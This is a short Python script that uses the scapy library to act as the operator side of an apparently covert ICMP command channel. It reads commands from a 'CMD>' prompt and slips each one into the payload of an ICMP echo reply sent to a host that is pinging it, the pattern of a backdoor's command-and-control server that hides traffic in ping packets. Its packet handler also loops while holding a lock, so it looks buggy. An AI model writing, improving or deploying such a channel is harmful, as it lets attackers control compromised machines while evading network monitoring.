from scapy.all import sniff, IP, ICMP, Raw, send
import threading

latest_cmd = None
cmd_ready = False
lock = threading.Lock()

def user_input():
    global latest_cmd, cmd_ready
    while True:
        cmd = input("CMD>")
        print("[+] Sent custom ICMP reply\n")

        with lock:
            latest_cmd = cmd.encode()
            cmd_ready = True


def handle_packet(pkt):
    global cmd_ready
    while True:

        if ICMP in pkt and pkt[ICMP].type == 8:  # Echo Request
            with lock:
                if not cmd_ready:
                    continue

                ip = pkt[IP]
                icmp = pkt[ICMP]
                reply = IP(dst=ip.src, src=ip.dst) / \
                ICMP(type=0, id=icmp.id, seq=icmp.seq) / \
                Raw(load=latest_cmd)
                send(reply, verbose=False)
                cmd_ready = False

threading.Thread(target=user_input, daemon=True).start()
sniff(filter="icmp", prn=handle_packet, store=False)